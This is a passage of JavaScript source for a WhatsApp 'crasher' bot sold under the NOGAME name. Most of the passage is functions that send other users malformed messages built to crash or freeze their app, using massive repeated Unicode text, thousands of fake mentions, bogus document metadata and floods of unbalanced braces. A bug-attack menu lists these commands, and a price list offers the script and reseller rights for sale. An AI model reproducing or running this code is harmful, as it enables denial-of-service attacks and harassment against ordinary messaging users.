᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴᬴".repeat(50),
								},
								nativeFlowMessage: {
									messageParamsJson: "{}",
								},
								contextInfo: {
									mentionedJid: ["628888888888@s.whatsapp.net", ...Array.from({
										length: 10000
									}, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net")],
									forwardingScore: 1,
									isForwarded: true,
									fromMe: false,
									participant: "0@s.whatsapp.net",
									remoteJid: "status@broadcast",
									quotedMessage: {
										documentMessage: {
											url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
											mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
											fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
											fileLength: "9999999999999",
											pageCount: 1316134911,
											mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
											fileName: "\u0000",
											fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
											directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
											mediaKeyTimestamp: "1724474503",
											contactVcard: true,
											thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
											thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
											thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
											jpegThumbnail: "",
										},
									},
								},
							},
						},
					},
				},
				{
					participant: {
						jid: target
					}
				}
			);
		};
	async function crashui2(target, ptcp = false) {
    await kirana.relayMessage(target, {
        groupMentionedMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        locationMessage: {
                            degreesLatitude: 0,
                            degreesLongitude: 0
                        },
                        hasMediaAttachment: true
                    },
                    body: {
                        text: "⏤͟͟͞͞𝐑𝐄𝐀𝐏𝐄𝐑 𝐕5⿻" + "ꦾ".repeat(300000)
                    },
                    nativeFlowMessage: {},
                    contextInfo: {
                        mentionedJid: Array.from({ length: 5 }, () => "1@newsletter"),
                        groupMentions: [{ groupJid: "1@newsletter", groupSubject: " 𝐑𝐄𝐀𝐏𝐄𝐑 𝐕5 " }]
                    }
                }
            }
        }
    }, { participant: { jid: target } }, { messageId: null });
}
async function IosMJ(target, Ptcp = false) {
      await kirana.relayMessage(
        target,
        {
          extendedTextMessage: {
            text: "⏤͟͟͞͞𝐍𝐎𝐆𝐀𝐌𝐄⿻" + "".repeat(90000),
            contextInfo: {
              stanzaId: "1234567890ABCDEF",
              participant: "0@s.whatsapp.net",
              quotedMessage: {
                callLogMesssage: {
                  isVideo: true,
                  callOutcome: "1",
                  durationSecs: "0",
                  callType: "REGULAR",
                  participants: [
                    {
                      jid: "0@s.whatsapp.net",
                      callOutcome: "1",
                    },
                  ],
                },
              },
              remoteJid: target,
              conversionSource: "source_example",
              conversionData: "Y29udmVyc2lvbl9kYXRhX2V4YW1wbGU=",
              conversionDelaySeconds: 10,
              forwardingScore: 99999999,
              isForwarded: true,
              quotedAd: {
                advertiserName: "Example Advertiser",
                mediaType: "IMAGE",
                jpegThumbnail:
                  "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAwAAADAQEBAQAAAAAAAAAAAAAABAUDAgYBAQEBAQEBAAAAAAAAAAAAAAAAAQIDBP/aAAwDAQACEAMQAAAAa4i3TThoJ/bUg9JER9UvkBoneppljfO/1jmV8u1DJv7qRBknbLmfreNLpWwq8n0E40cRaT6LmdeLtl/WZWbiY3z470JejkBaRJHRiuE5vSAmkKoXK8gDgCz/xAAsEAACAgEEAgEBBwUAAAAAAAABAgADBAUREiETMVEjEBQVIjJBQjNhYnFy/9oACAEBAAE/AMvKVPEBKqUtZrSdiF6nJr1NTqdwPYnNMJNyI+s01sPoxNbx7CA6kRUouTdJl4LI5I+xBk37ZG+/FopaxBZxAMrJqXd/1N6WPhi087n9+hG0PGt7JMzdDekcqZp2bZjWiq2XAWBTMyk1XHrozTMepMPkwlDrzff0vYmMq3M2Q5/5n9WxWO/vqV7nczIflZWgM1DTktauxeiDLPyeKaoD0Za9lOCmw3JlbE1EH27Ccmro8aDuVZpZkRk4kTHf6W/77zjzLvv3ynZKjeMoJH9pnoXDgDsCZ1ngxOPwJTULaqHG42EIazIA9ddiDC/OSWlXOupw0Z7kbettj8GUuwXd/wBZHQlR2XaMu5M1q7pK5g61XTWlbpGzKWdLq37iXISNoyhhLscK/PYmU1ty3/kfmWOtSgb9x8pKUZyf9CO9udkfLNMbTKEH1VJMbFxcVfJW0+9+B1JQlZ+NIwmHqFWVeQY3JrwR6AmblcbwP47zJZWs5Kej6mh4g7vaM6noJuJdjIWVwJfcgy0rA6ZZd1bYP8jNIdDQ/FBzWam9tVSPWxDmPZk3oFcE7RfKpExtSyMVeCepgaibOfkKiXZVIUlbASB1KOFfLKttHL9ljUVuxsa9diZhtjUVl6zM3KsQIUsU7xr7W9uZyb5M/8QAGxEAAgMBAQEAAAAAAAAAAAAAAREAECBRMWH/2gAIAQIBAT8Ap/IuUPM8wVx5UMcJgr//xAAdEQEAAQQDAQAAAAAAAAAAAAABAAIQESEgMVFh/9oACAEDAQE/ALY+wqSDk40Op7BTMEOywVPXErAhuNMDMdW//9k=",
                caption: "This is an ad caption",
              },
              placeholderKey: {
                remoteJid: "0@s.whatsapp.net",
                fromMe: false,
                id: "ABCDEF1234567890",
              },
              expiration: 86400,
              ephemeralSettingTimestamp: "1728090592378",
              ephemeralSharedSecret:
                "ZXBoZW1lcmFsX3NoYXJlZF9zZWNyZXRfZXhhbXBsZQ==",
              externalAdReply: {
                title: "Ueheheheeh",
                body: "Kmu Ga Masalah Kan?" + "".repeat(200),
                mediaType: "VIDEO",
                renderLargerThumbnail: true,
                previewTtpe: "VIDEO",
                thumbnail:
                  "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAwAAADAQEBAQAAAAAAAAAAAAAABAUDAgYBAQEBAQEBAAAAAAAAAAAAAAAAAQIDBP/aAAwDAQACEAMQAAAAa4i3TThoJ/bUg9JER9UvkBoneppljfO/1jmV8u1DJv7qRBknbLmfreNLpWwq8n0E40cRaT6LmdeLtl/WZWbiY3z470JejkBaRJHRiuE5vSAmkKoXK8gDgCz/xAAsEAACAgEEAgEBBwUAAAAAAAABAgADBAUREiETMVEjEBQVIjJBQjNhYnFy/9oACAEBAAE/AMvKVPEBKqUtZrSdiF6nJr1NTqdwPYnNMJNyI+s01sPoxNbx7CA6kRUouTdJl4LI5I+xBk37ZG+/FopaxBZxAMrJqXd/1N6WPhi087n9+hG0PGt7JMzdDekcqZp2bZjWiq2XAWBTMyk1XHrozTMepMPkwlDrzff0vYmMq3M2Q5/5n9WxWO/vqV7nczIflZWgM1DTktauxeiDLPyeKaoD0Za9lOCmw3JlbE1EH27Ccmro8aDuVZpZkRk4kTHf6W/77zjzLvv3ynZKjeMoJH9pnoXDgDsCZ1ngxOPwJTULaqHG42EIazIA9ddiDC/OSWlXOupw0Z7kbettj8GUuwXd/wBZHQlR2XaMu5M1q7p5g61XTWlbpGzKWdLq37iXISNoyhhLscK/PYmU1ty3/kfmWOtSgb9x8pKUZyf9CO9udkfLNMbTKEH1VJMbFxcVfJW0+9+B1JQlZ+NIwmHqFWVeQY3JrwR6AmblcbwP47zJZWs5Kej6mh4g7vaM6noJuJdjIWVwJfcgy0rA6ZZd1bYP8jNIdDQ/FBzWam9tVSPWxDmPZk3oFcE7RfKpExtSyMVeCepgaibOfkKiXZVIUlbASB1KOFfLKttHL9ljUVuxsa9diZhtjUVl6zM3KsQIUsU7xr7W9uZyb5M/8QAGxEAAgMBAQEAAAAAAAAAAAAAAREAECBRMWH/2gAIAQIBAT8Ap/IuUPM8wVx5UMcJgr//xAAdEQEAAQQDAQAAAAAAAAAAAAABAAIQESEgMVFh/9oACAEDAQE/ALY+wqSDk40Op7BTMEOywVPXErAhuNMDMdW//9k=",
                sourceType: " x ",
                sourceId: " x ",
                sourceUrl: "https://kirana_apex_zephyr",
                mediaUrl: "https://kirana_apex_zephyr",
                containsAutoReply: true,
                renderLargerThumbnail: true,
                showAdAttribution: true,
                ctwaClid: "ctwa_clid_example",
                ref: "ref_example",
              },
              entryPointConversionSource: "entry_point_source_example",
              entryPointConversionApp: "entry_point_app_example",
              entryPointConversionDelaySeconds: 5,
              disappearingMode: {},
              actionLink: {
                url: "https://kirana_apex_zephyr",
              },
              groupSubject: "Example Group Subject",
              parentGroupJid: "6287888888888-1234567890@g.us",
              trustBannerType: "trust_banner_example",
              trustBannerAction: 1,
              isSampled: false,
              utm: {
                utmSource: "utm_source_example",
                utmCampaign: "utm_campaign_example",
              },
              forwardedNewsletterMessageInfo: {
                newsletterJid: "120363420392553681@newsletter",
                serverMessageId: 1,
                newsletterName: " target ",
                contentType: "UPDATE",
                accessibilityText: " target ",
              },
              businessMessageForwardInfo: {
                businessOwnerJid: "0@s.whatsapp.net",
              },
              smbcayCampaignId: "smb_cay_campaign_id_example",
              smbServerCampaignId: "smb_server_campaign_id_example",
              dataSharingContext: {
                showMmDisclosure: true,
              },
            },
          },
        },
        Ptcp
          ? {
              participant: {
                jid: target,
              },
            }
          : {}
      );
    }
    
async function sendOfferCall(target) {
    try {
        await kirana.offerCall(target);
        console.log(chalk.white.bold(`Success Send Offer Call To Target`));
    } catch (error) {
        console.error(chalk.white.bold(`Failed Send Offer Call To Target:`, error));
    }
}

async function sendOfferVideoCall(target) {
    try {
        await kirana.offerCall(target, { 
        video: true 
        });
        console.log(chalk.white.bold(`Success Send Offer Video Call To Target`));
    } catch (error) {
        console.error(chalk.white.bold(`Failed Send Offer Video Call To Target:`, error));
    }
}

async function ForceXsystem(kirana, target) {
  let message = {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2,
        },
        interactiveMessage: {
          contextInfo: {
            mentionedJid: [target],
            isForwarded: true,
            forwardingScore: 99999999,
            businessMessageForwardInfo: {
              businessOwnerJid: target,
            },
          },
          body: {
            text: "༑⌁⃰Manolo Is hereཀ‌‌🦠" + "ꦾ".repeat(35000),
          },
          nativeFlowMessage: {
            messageParamsJson: "{".repeat(15000),
            buttons: [
              {
              name: "single_select",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "call_permission_request",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "cta_url",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "cta_call",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "cta_copy",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "cta_reminder",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "cta_cancel_reminder",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "address_message",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "send_location",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "quick_reply",
              ParamsJson: "{".repeat(15000),
              version: 3
              },
              {
              name: "mpm",
              ParamsJson: "{".repeat(10000),
              version: 3
              },
            ],
          },
        },
      },
    },
  };

  await kirana.relayMessage(target, message, {
    participant: { jid: target },
  });
}

async function Crashui(target) {
      let Crash = "༑⌁⃰NOGAME Is hereཀ‌‌🦠" + "ꦾ".repeat(65000);
      await kirana.relayMessage(
        target,
        {
          locationMessage: {
            degreesLatitude: 999.03499999999999,
            degreesLongitude: -999.03499999999999,
            name: Crash,
            url: "https://youtube.com/@DavaExploit",
            address: "𑇂𑆵𑆴𑆿".repeat(45000),
          },
          hasMediaAttachment: true,
        },
        {
          participant: {
           jid: target,
           mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from({ length: 30000 }, () =>
                  "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                  ),
                 ]
          },
        }
      );
    }
// Command handler
switch (command) {
//========[ Menu Utama ]========//
case 'menu':
case 'pot': {
    await kirana.sendMessage(m.chat, {
        react: { text: `🌑`, key: m.key }
    });

    const tramenu =
        '┏━[ *"Bienvenue dans le menu"*.    ]\n' +
        '┃ 𝗦𝗖𝗥𝗜𝗣𝗧   : CRASHER  𝗖𝗥𝗔𝗦𝗛 𝗩1\n' +
        '┃ 𝗕𝗢𝗧𝗡𝗔𝗠𝗘 : 𝐍𝐎𝐆𝐀𝐌𝐄\n' +
        '┗━ 𝗧𝗘𝗟𝗘𝗚𝗥𝗔𝗠 : http://t.me/NOGAME_MD_bot\n'

    await kirana.sendMessage(m.chat, {
        image: { url: 'https://files.catbox.moe/bkials.jpeg' }, // ✅ URL kamu
        caption: tramenu ,
  footer: "NOGAME",
  buttons: [
    {
      buttonId: '.belisc',
      buttonText: {
        displayText: '𝙱𝙴𝙻𝙸 𝚂𝙲'
      },
      type: 1,
    },
    {
    buttonId: 'action',
    buttonText: {
    displayText: '𝐍𝐎𝐆𝐀𝐌𝐄V1'
    },
    type: 4,
      nativeFlowInfo: {
        name: 'single_select',
        paramsJson: JSON.stringify({
          title: 'CRASHERV1,
          sections: [
            {
              title: namaowner,
              highlight_label: 'powered by : 𝐍𝐎𝐆𝐀𝐌𝐄',
              rows: [
                {
                  header: 'ᴏᴡɴᴇʀ ᴍᴇɴᴜ',
                  title: 'owner',
                  description: 'pour afficher la fonction propriétaire',
                  id: '.ownermenu',
                },
                {
                  header: 'ʙᴜɢ ᴍᴇɴᴜ',
                  title: 'NOGAME ATTACK',
                  description: 'pour afficher le menu des bugs',
                  id: '.bugnogame',
                },
              ],
            },
          ],
        }),
      },
    },
  ],
  headerType: 1,
  viewOnce: true
}, { quoted: qtext2 })
kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/menu.mp3'), mimetype:'audio/mpeg', ptt: true});
}
break
//========[ Thanks To ]========//
case 'tqto' : {
await kirana.sendMessage(m.chat, { react: { text: `🕊️`, key: m.key }});
terimakasih = 
`
╭─ \`⁅: 𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨 :⁆\`──◈
║ ╼ *☐ 𝐍𝐎𝐆𝐀𝐌𝐄 ( Dev )*
╰───────────────────◈
`
kirana.sendMessage(m.chat, {image: {url: imgmenu }, caption: terimakasih ,
  footer: "Crasher V1",
  buttons: [
    {
      buttonId: '.DBP',
      buttonText: {
        displayText: 'ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ '
      },
      type: 1,
    },
    {
    buttonId: 'action',
    buttonText: {
    displayText: 'Crasher V1'
    },
    type: 4,
      nativeFlowInfo: {
        name: 'single_select',
        paramsJson: JSON.stringify({
          title: '𝐍𝐎𝐆𝐀𝐌𝐄 V1',
          sections: [
            {
              title: namaowner,
              highlight_label: 'powered by : 𝐍𝐎𝐆𝐀𝐌𝐄',
              rows: [
                {
                  header: 'ᴏᴡɴᴇʀ ᴍᴇɴᴜ',
                  title: 'owner',
                  description: 'Affichage des fonctionnalités du propriétaire',
                  id: '.ownermenu',
                },
                {
                  header: 'ʙᴜɢ ᴍᴇɴᴜ',
                  title: '𝐍𝐎𝐆𝐀𝐌𝐄 ATTACK',
                  description: 'Affichage du bug du menu du MODULE Crash',
                  id: '.bugmanolo',
                },
              ],
            },
          ],
        }),
      },
    },
  ],
  headerType: 1,
  viewOnce: true
}, { quoted: qtext2 })
kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/menu.mp3'), mimetype:'audio/mpeg', ptt: true});
}
break
//========[ Beli Script ]========//
case '𝐍𝐎𝐆𝐀𝐌𝐄': {
let teks =`
*\`Harga PO Script\`*
> *Enc ?* 10k*

*\`Harga Rilis Script\`*
> *Enc ? 15k*

*\`Seller Script MODUL\`*
> *Reseller Script ? 30k*
> *PT Script ? 50k*

*Benefit*
- Les revendeurs peuvent vendre leurs SC et obtenir ceux sans ENC/ENC.
- Les propriétaires peuvent ouvrir des options de revendeur SC et vendre leurs SC également.
`;
let msg = generateWAMessageFromContent(m.chat, {
 viewOnceMessage: {
   message: {
       "messageContextInfo": {
         "deviceListMetadata": {},
         "deviceListMetadataVersion": 2
       },
       interactiveMessage: proto.Message.InteractiveMessage.create({
         body: proto.Message.InteractiveMessage.Body.create({
           text: teks
         }),
         footer: proto.Message.InteractiveMessage.Footer.create({
           text: "ACHETER CLIQUEZ SUR LE BOUTON CI-DESSOUS"
         }),
         header: proto.Message.InteractiveMessage.Header.create({
           title: `🛒 \`𝐍𝐎𝐆𝐀𝐌𝐄 Developer\``,
           subtitle: "",
           hasMediaAttachment: true,
         ...(await prepareWAMessageMedia({ image: { url: "https://i.ibb.co/DHXzVYb0/shaban-md.png" } }, { upload: kirana.waUploadToServer }))}),
         nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
           buttons: [
             {
                "name": "cta_url",
                "buttonParamsJson": `{\"display_text\":\"🛍 Buy Script\",\"url\":\"https://wa.me/6289525836452\",\"merchant_url\":\"https://www.google.com\"}`
             },
             {
                "name": "cta_url",
                "buttonParamsJson": `{\"display_text\":\"🐉Saluran Official\",\"url\":\"https://whatsapp.com/channel/0029Vb6HeCC8qIzty2gOoF2Q\",\"merchant_url\":\"https://www.google.com\"}`
             }
          ],
         })
       })
   }
 }
}, {})

await kirana.relayMessage(m.chat, msg.message, { messageId: msg.key.id })
}
break
//========[ Autres Menu ]========//
case 'ownermenu' : {
await kirana.sendMessage(m.chat, { react: { text: `❤️`, key: m.key }});
fitursc = 
`
   *Owner Menu*       
> ➳ .addowner   
> ➳ .delowner   
> ➳ .addprem  
> ➳ .delprem   
> ➳ .public   
> ➳ .self 
> ➳ .statusbot   
> ➳ .autotyping-on   
> ➳ .autotyping-off   
> ➳ .hidetag     
> 😑 .kick
`
await kirana.sendMessage(m.chat, {
        image: { url: 'https://files.catbox.moe/bkials.jpeg' }, caption: fitursc ,
  footer: "a Crasher V1",
  buttons: [
    {
      buttonId: '.𝐍𝐎𝐆𝐀𝐌𝐄',
      buttonText: {
        displayText: '𝐍𝐎𝐆𝐀𝐌𝐄 𝚂𝙲'
      },
      type: 1,
    },
    {
    buttonId: 'action',
    buttonText: {
    displayText: '𝐍𝐎𝐆𝐀𝐌𝐄𝚅1'
    },
    type: 4,
      nativeFlowInfo: {
        name: 'single_select',
        paramsJson: JSON.stringify({
          title: '𝐍𝐎𝐆𝐀𝐌𝐄𝚅1',
          sections: [
            {
              title: namaowner,
              highlight_label: 'powered by :𝙰𝚂𝚂𝙰𝙸𝙽',
              rows: [
                {
                  header: 'ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ',
                  title: 'sk7',
                  description: 'pour revenir au menu principal',
                  id: '.sk7',
                },
                {
                  header: 'ʙᴜɢ ᴍᴇɴᴜ',
                  title: '𝐍𝐎𝐆𝐀𝐌𝐄 ATTACK',
                  description: 'pour afficher le menu des bugs',
                  id: '.𝐍𝐎𝐆𝐀𝐌𝐄 ATTACK',
                },
              ],
            },
          ],
        }),
      },
    },
  ],
  headerType: 1,
  viewOnce: true
}, { quoted: qtext2 })
kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/menu.mp3'), mimetype:'audio/mpeg', ptt: true});
}
break
//========[ Bug Menu ]========//
case 'manolo' : case '𝐍𝐎𝐆𝐀𝐌𝐄ATTACK' :{
await kirana.sendMessage(m.chat, { react: { text: `🌑`, key: m.key }});
bugmenu = 
`
╔═══【🕷️BUG DELAY HARD🕷️══════╗
║ • .delay-hard                       
║ • .x-nogame                        
║ • .stun1                           
║ • .stun2                           
╚══════════════════════════╝

╔═══【🩸 BUG BLANK ™FORCE 🩸═══╗
║ • .system-blank                 
║ • .splash-ios                     
║ • .assain-force                  
║ • .x-lana                        
║ • .argus                        
║ • .cihuy                        
╚══════════════════════════╝

╔═════【🐉 B̸U̸G̸ ̸CRASHER̸🐉 】═════╗
║ • .x-crash              
║ • .agusfc               
║ • .invis                
║ • .delaymaker           
║ • .assain-attack-delay  
╚══════════════════════════╝

╔═════【🐉 B̸U̸G̸ ̸G̸R̸U̸P̸ 🐉】═════╗
║ • .😂 utiliser en GB   
║ • .🤡 utiliser en GB   
║ • .🐉 utiliser en GB  
║ • .🩸 utiliser en GB  
╚═════════════════════════╝

╔═══════【⚠️RÈGLES ═════════════════════🕷️
║ Je ne cherche pas la lumière je suis la nuit🤡🩸   🕷️
║ Utilisez .argus si vous voulez du vide.               🕷️ 
╚════════════════════════════════════ 🕷️
`
await kirana.sendMessage(m.chat, {
        image: { url: 'https://files.catbox.moe/6uhbsa.jpg' },  caption: bugmenu ,
  footer: "",
  buttons: [
    {
      buttonId: '.𝐍𝐎𝐆𝐀𝐌𝐄',
      buttonText: {
        displayText: '𝐍𝐎𝐆𝐀𝐌𝐄 𝚂𝙲'
      },
      type: 1,
    },
    {
    buttonId: 'action',
    buttonText: {
    displayText: 'Crasher 𝚅1'
    },
    type: 4,
      nativeFlowInfo: {
        name: 'single_select',
        paramsJson: JSON.stringify({
          title: '',
          sections: [
            {
              title: namaowner,
              highlight_label: 'powered by : 𝐍𝐎𝐆𝐀𝐌𝐄',
              rows: [
                {
                  header: 'ᴏᴡɴᴇʀ ᴍᴇɴᴜ',
                  title: 'owner',
                  description: 'pour afficher ses propres fonctionnalitésr',
                  id: '.ownermenu',
                },
                {
                  header: 'ʙᴜɢ ᴍᴇɴᴜ',
                  title: '𝐍𝐎𝐆𝐀𝐌𝐄 ATTACK',
                  description: 'pour afficher le menu des bugs',
                  id: '.nogame',
                },
              ],
            },
          ],
        }),
      },
    },
  ],
  headerType: 1,
  viewOnce: true
}, { quoted: qtext2 })
kirana.sendMessage(m.chat, {audio: fs.readFileSync('./media/menu.mp3'), mimetype:'audio/mpeg', ptt: true});
}
break
//========[ Owner Fitur ]========//
case "addowner": case "addown": {
if (!isOwner) return mayzreply(msg.owner)
if (m.quoted || text) {
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (owner2.includes(orang) || orang == global.owner) return mayzreply(`Nombre ${orang.split("@")[0]} Déjà dans la base de données des propriétaires`)
if (orang == botNumber) return mayzreply("Impossible d'ajouter le numéro de bot à la base de données des propriétaires t'es pas Manolo frangin😑 !")
let check = await kirana.onWhatsApp(`${orang.split("@")[0]}`)
if (check.length < 1) return mayzreply(`Nomor ${orang.split("@")[0]} Non inscrit sur WhatsApp`)
await owner2.push(orang)
await fs.writeFileSync("./database/owner.json", JSON.stringify(owner2, null, 2))
mayzreply(`*Propriété ajoutée avec succèsr ✅*
Nomor ${orang.split("@")[0]} Ajouté avec succès à la base de données des propriétaires`)
} else {
